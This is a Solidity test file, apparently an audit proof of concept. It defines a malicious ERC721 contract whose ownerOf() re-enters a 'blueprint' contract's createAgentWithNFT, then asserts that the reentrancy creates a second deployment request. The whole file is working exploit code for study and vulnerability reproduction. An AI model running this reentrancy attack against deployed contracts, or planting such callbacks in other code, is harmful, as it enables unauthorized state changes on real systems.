// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "@openzeppelin/contracts/token/ERC721/IERC721.sol";

contract ReentrantNFT_9112_L06_r1 is IERC721 {
    address public target;
    address public attacker;
    bytes32 public reentrantProjectId;
    uint256 public tokenId;

    constructor(address _target, address _attacker, bytes32 _reentrantProjectId, uint256 _tokenId) {
        target = _target;
        attacker = _attacker;
        reentrantProjectId = _reentrantProjectId;
        tokenId = _tokenId;
    }

    function ownerOf(uint256) public view override returns (address) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            reentrantProjectId, "proposal2", address(0), "https://x", tokenId
        );
        address t = target;
        assembly {
            let ok := call(gas(), t, 0, add(data, 0x20), mload(data), 0, 0)
        }
        return attacker;
    }

    function balanceOf(address) public pure override returns (uint256) { return 0; }
    function transferFrom(address, address, uint256) public override {}
    function approve(address, uint256) public override {}
    function getApproved(uint256) public pure override returns (address) { return address(0); }
    function setApprovalForAll(address, bool) public override {}
    function isApprovedForAll(address, address) public pure override returns (bool) { return false; }
    function safeTransferFrom(address, address, uint256, bytes calldata) public override {}
    function safeTransferFrom(address, address, uint256) public override {}
    function supportsInterface(bytes4) public pure override returns (bool) { return false; }
}

contract Exploit_9112_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xBEEF);
        _attacker(attacker);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));

        ReentrantNFT_9112_L06_r1 nft = new ReentrantNFT_9112_L06_r1(address(blueprint), attacker, pid2, 1);

        // Owner sets malicious NFT contract
        blueprint.setNFTContractAddress(address(nft));

        // Attacker calls createAgentWithNFT
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pid1, "proposal", address(0), "https://x", 1);

        // Assert two deployment requests were created (reentrancy)
        assertEq(blueprint.totalDeploymentRequest(), 2, "reentrancy did not create second request");
    }
}
